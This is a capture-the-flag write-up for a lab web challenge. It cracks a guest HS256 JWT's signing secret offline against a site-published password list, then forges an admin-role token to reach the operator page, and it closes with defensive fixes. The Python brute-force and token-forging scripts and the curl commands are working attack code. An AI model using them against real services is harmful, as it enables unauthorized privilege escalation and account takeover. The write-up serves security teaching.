# Abay Cloud console

- **Category:** Web Security
- **Difficulty:** Easy
- **Target:** per-instance lab URL (`<id>.lab.bunabyte.com`)
- **Flag format:** `bunabyte{...}`

## Overview

Abay Cloud is a small cloud-hosting status site. It hands every visitor a signed guest token and promises the admin page is operators-only. The catch is in the prompt itself: the team "audits staff and service credentials against a list of commonly used passwords" and publishes that list on the site. The goal was to become an operator.

The whole challenge is in that theme — the guest token is an `HS256` JWT, and the published password list is the wordlist you crack its signing secret against. Crack the secret, re-sign a token with an elevated role, and the admin page opens.

## 1. Recon

The front page (`/`) is a status dashboard with a **Continue as guest** button (`POST /guest`) and links to `/console` and `/security`.

`POST /guest` responds `302 -> /console` and sets a session cookie:

```http
set-cookie: token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJndWVzdCIsInJvbGUiOiJ1c2VyIiwiZXhwIjox...; Path=/; HttpOnly; SameSite=Lax
```

Decoding the token confirms a standard `HS256` JWT:

```json
// header
{"alg":"HS256","typ":"JWT"}
// payload
{"sub":"guest","role":"user","exp":17988...}
```

Loading `/console` with that cookie shows a read-only workspace signed in as `guest (user)`, with an **Operator area** link pointing at `/admin`.

## 2. The Published Wordlist

The `/security` page spells out the weakness and links the audit list:

> We audit staff and service credentials against a list of commonly used passwords. The list we check against is public: `common-passwords.txt`.

```bash
curl -s https://<id>.lab.bunabyte.com/common-passwords.txt
```

It is a short list (21 entries) of the usual suspects — `password`, `123456`, `qwerty`, `letmein`, `admin`, `sunshine2023/2024/2025`, `passw0rd`, `changeme`, `secret`, and so on.

## 3. Cracking the HS256 Secret

Because the token is `HS256`, its signature is an HMAC-SHA256 over `header.payload` keyed with a server-side secret. If that secret is one of the published passwords, we can recover it offline — no requests needed:

```python
import hmac, hashlib, base64

tok = "<guest JWT from the token cookie>"
h, p, s = tok.split(".")
signing = (h + "." + p).encode()
sig = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

for pw in open("common-passwords.txt").read().split():
    if hmac.new(pw.encode(), signing, hashlib.sha256).digest() == sig:
        print("SECRET:", pw)
        break
```

The secret falls out of the list immediately:

```text
SECRET: sunshine2024
```

## 4. Forging an Operator Token

With the secret known, I can mint any token I like. The guest carried `role: user`; the admin page checks role, so I re-sign with an elevated role (and a fresh `exp`):

```python
import hmac, hashlib, base64, json, time

sec = b"sunshine2024"
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()

header  = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
payload = b64(json.dumps({"sub": "admin", "role": "admin", "exp": int(time.time()) + 3600}, separators=(",", ":")).encode())
sig     = b64(hmac.new(sec, f"{header}.{payload}".encode(), hashlib.sha256).digest())

print(f"{header}.{payload}.{sig}")
```

A quick check of which role value the gate wants:

- `role: operator` -> `/admin` returns **Forbidden** ("Your role does not allow access to this area.")
- `role: admin` -> `/admin` returns the **Operator area**.

```bash
curl -s --cookie "token=$FORGED" https://<id>.lab.bunabyte.com/admin
```

The admin page greets `admin` and prints the "Platform master API key", which is the flag.

## Flag

```text
bunabyte{****************}
```

## Takeaway

An `HS256` JWT is only as strong as its signing secret. Here the secret was a weak password sitting on the very wordlist the site published, so the token could be cracked offline and re-signed with any claims — role included.

Fixes:

- Use a long, random, high-entropy signing secret (or asymmetric `RS256`/`ES256` so the public surface can't sign).
- Never let a credential that protects tokens overlap with a human-memorable/common password, and never publish anything that narrows it.
- Enforce the expected `alg` server-side and authorize on a trusted server-side session, not solely on a client-held claim.
